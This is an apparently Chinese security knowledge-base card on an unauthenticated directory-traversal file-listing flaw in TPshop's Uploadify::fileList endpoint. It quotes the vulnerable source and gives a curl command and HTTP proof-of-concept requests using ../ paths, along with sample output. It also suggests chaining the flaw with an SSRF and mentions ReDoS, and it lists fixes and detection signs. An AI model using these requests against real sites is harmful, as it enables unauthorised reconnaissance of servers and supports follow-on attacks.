---
id: web-php-file-inclusion-tpshop-uploadify-filelist-path-traversal
title: TPshop 前台 Uploadify::fileList 目录遍历：path 参数拼入 UPLOAD_PATH 后 getfiles 递归列举，type 非 Images/Flash 走 default allowFiles='.+' 列出任意目录文件
type: scenario
domain: web
path: web/php/file-inclusion
technique: tpshop-uploadify-filelist-path-traversal-listing
tags:
- php
- tpshop
- thinkphp
- path-traversal
- directory-listing
- file-listing
- info-disclosure
- unauth
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1323
  verified_at: '2026-12-16T14:48:54+08:00'
  notes: 已对照原文与 12 张图核对：01 图 Uploadify::fileList 源码（type 默认 Images、default .+、path=UPLOAD_PATH.'user/'.cookie('user_id').'/'.I('path','temp')），02 图 getfiles 递归 opendir/readdir+preg_match 且 key 直接拼正则，03 图 path=../../../application 返回 JSON 目录列表，07/09 图 path=../../upload/qr_code 列出随机名 png；与 bosscms/ueditor listfile 等卡为不同 CMS/触发，dedup 仅自匹配。注：图02 源码扩展名正则为 /.($allowFiles)$/i（点未转义），卡内写法 /\.(<allowFiles>)$/i 属等价语义转述，不影响结论。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-tpshop-uploadify-filelist-path-traversal/
draft: false
kb_aliases:
- TPshop 目录遍历
- Uploadify fileList 穿越
- TPshop 文件列表遍历
- fileList path 任意目录列举
- TPshop 前台目录浏览
---

## 一句话结论

TPshop 前台 `/index.php/home/Uploadify/fileList` 把 GET 参数 `path`（`I('path','temp')`）未经校验拼进 `UPLOAD_PATH.'user/'.cookie('user_id').'/'` 后交给 `getfiles()` 递归 `opendir/readdir` 列举；`type` 取非 Images/Flash 的任意值时走 `default` 分支 `$allowFiles='.+'`，所有扩展名的普通文件都会列入 JSON 返回。请求 `fileList?type=a&path=../../../application` 即可未授权列出站点任意目录的文件名、路径与 mtime，用于信息收集/定位文件（也可以用来定位 SSRF 落盘的随机名文件）。

## 原理

- **注入点**：`Uploadify::fileList()`（`application/home/controller/Uploadify.php`）：
  ```php
  $type = I('type','Images');
  switch($type){
      case 'Images': $allowFiles = 'png|jpg|jpeg|gif|bmp'; break;
      case 'Flash' : $allowFiles = 'flash|swf'; break;
      default : $allowFiles = '.+';
  }
  $path = UPLOAD_PATH.'user/'.cookie('user_id').'/'.I('path','temp');
  ...
  $files = $this->getfiles($path, $allowFiles, $key);
  ```
  `path` 完全用户可控且无 `../` 过滤/realpath 校验，可穿越到 `UPLOAD_PATH/user/<user_id>/` 之外（如 `../../../application`）。
- **递归列举**：`getfiles()` 对目录 `opendir`、对 `is_dir` 的子目录递归；对普通文件做双重 `preg_match`：扩展名 `/\.(<allowFiles>)$/i` 与关键字 `/.*<key>.*/i`（`key` 直接拼进正则、未转义），命中即 `$files[] = ['url'=>'/'.$path2, 'name'=>$file, 'mtime'=>filemtime($path2)]`，最终输出 JSON `{"state":"SUCCESS","list":[...],"start":0,"total":N}`。
- **放行所有后缀**：`type` 传任意未知值（如 `a`）走 `default: $allowFiles='.+';`，`.+` 匹配任意点号后缀（含 .php/.html/无扩展名），无需限定图片。
- **未授权**：`Uploadify` 属前台 `home` 模块控制器，该方法不要求登录；`cookie('user_id')` 仅用于拼路径，可传任意值/留空（URL 返回里保留 `../` 段）。
- 该端点只做列表不读文件内容，但返回的 `url` 与 `name` 可用于推断真实相对路径（例：`/public/upload/user/v/../../../application/common.php`）。

## 触发条件

- 目标为 TPshop 部署，前台 `home` 模块的 `Uploadify/fileList` 方法可访问（原文未标版本号）。
- 不需要登录（前台控制器）；`path` 参数可穿越且目录对 Web 进程可读，`open_basedir` 未限制。
- `type` 传非 `Images`/`Flash` 的值即可列出任意扩展名文件。

## 利用步骤

1. 直接请求（`type` 任意非 Images/Flash 值）：
   ```bash
   curl 'http://target/index.php/home/Uploadify/fileList?type=a&path=../../../application'
   ```
2. 从 JSON `list` 中获取目录内文件名、url、mtime；用 `path=../../../application/home/controller` 等逐层枚举。
3. 可用 `key` 参数做正则过滤（如 `key=config`、`key=\.php`），用 `size`/`start` 分页。
4. 结合同文章的 SSRF（`home/index/qr_code` 响应落盘到 `upload/qr_code`）：用 `path=../../upload/qr_code` 枚举新出现的随机名 png 再读取内容。

## PoC

```http
GET /index.php/home/Uploadify/fileList?type=a&path=../../../application HTTP/1.1
Host: 127.0.0.1
```

```text
{"state":"SUCCESS","list":[
  {"url":"\/public\/upload\/user\/v\/..\/..\/..\/application\/common.php","name":"common.php","mtime":1540260088},
  {"url":"\/public\/upload\/user\/v\/..\/..\/..\/application\/command.php","name":"command.php","mtime":1540260088},
  {"url":"\/public\/upload\/user\/v\/..\/..\/..\/application\/tags.php","name":"tags.php","mtime":1540260088},
  {"url":"\/public\/upload\/user\/v\/..\/..\/..\/application\/mobile\/controller\/Article.php","name":"Article.php","mtime":1540260088}
],"start":0,"total":...}
```

```http
GET /index.php/home/Uploadify/fileList?type=a&path=../../upload/qr_code HTTP/1.1
Host: 127.0.0.1
```

```text
{"state":"SUCCESS","list":[
  {"url":"\/public\/upload\/user\/v\/..\/..\/upload\/qr_code\/15573116317920.png","name":"15573116317920.png","mtime":1557311631},
  ...
],"start":0,"total":3}
```

## 变体与关联

- 变体：`type=Images`/`type=Flash` 时 `allowFiles` 限定图片/flash 后缀；`default` 的 `.+` 通配所有扩展名。`key` 未转义直接进正则（可做正则筛选，也可构造 ReDoS）。
- 变体：文中 URL 使用 `//index.php/home/...` 双斜杠形式（兼容不同重写规则）。
- 关联：[[web-php-file-inclusion-kindeditor-file-manager-json-root-traversal]]（另一 CMS 的目录遍历列举）、[[web-php-file-inclusion-manage-file-param-wfuzz-traversal]]、[[web-generic-ssrf-tpshop-qr-code-head-pic-curl-response-file-echo]]（同文章 SSRF 落盘文件靠本端点枚举回显）。
- 边界：目录不可读/`open_basedir` 限制时失败；`cookie('user_id')` 含 `/` 等字符会影响拼接路径但可穿越；更高版本 TPshop 若加了过滤则失效。

## 检测与防御

- 修复：`path` 做 `realpath` 后限定在 `UPLOAD_PATH/user/<user_id>/` 之内，拒绝 `..`；不给前台接口无鉴权目录列举。
- 加固：`key` 参数转义后再进正则（`preg_quote`）；关闭生产环境详细输出；上传目录禁止目录浏览。
- 检测：`Uploadify/fileList` 请求的 `path` 含 `../` 或跨目录；短时间大量 fileList 请求逐目录枚举；请求 `upload/qr_code` 等非用户目录。
